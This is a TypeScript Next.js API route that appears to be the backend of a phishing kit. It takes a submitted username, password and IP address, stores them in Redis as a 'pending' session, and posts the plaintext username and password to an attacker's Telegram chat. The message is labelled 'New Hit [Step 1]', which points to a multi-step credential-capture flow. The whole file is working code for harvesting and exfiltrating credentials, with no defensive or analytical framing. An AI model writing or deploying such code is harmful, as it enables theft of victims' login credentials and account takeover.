import { NextResponse } from 'next/server';
import { Redis } from '@upstash/redis';

// Initialize Redis directly inside the route to avoid path resolution errors
const redis = new Redis({
  url: process.env.UPSTASH_REDIS_REST_URL || '',
  token: process.env.UPSTASH_REDIS_REST_TOKEN || '',
});

export async function POST(request: Request) {
  try {
    const { username, password, ip } = await request.json();
    
    const sessionId = 'sess_' + Math.random().toString(36).substring(2, 10);
    const sessionData = { username, password, ip, status: 'pending' };

    await redis.set(`session:${sessionId}`, JSON.stringify(sessionData), { ex: 3600 });

    const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

    if (BOT_TOKEN && CHAT_ID) {
      await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: CHAT_ID,
          text: `🚨 *New Hit [Step 1]*\n👤 User: \`${username}\`\n🔑 Pass: \`${password}\``,
          parse_mode: 'Markdown'
        })
      });
    }

    return NextResponse.json({ success: true, sessionId });
  } catch {
    return NextResponse.json({ success: false, message: 'Server error' }, { status: 500 });
  }
}
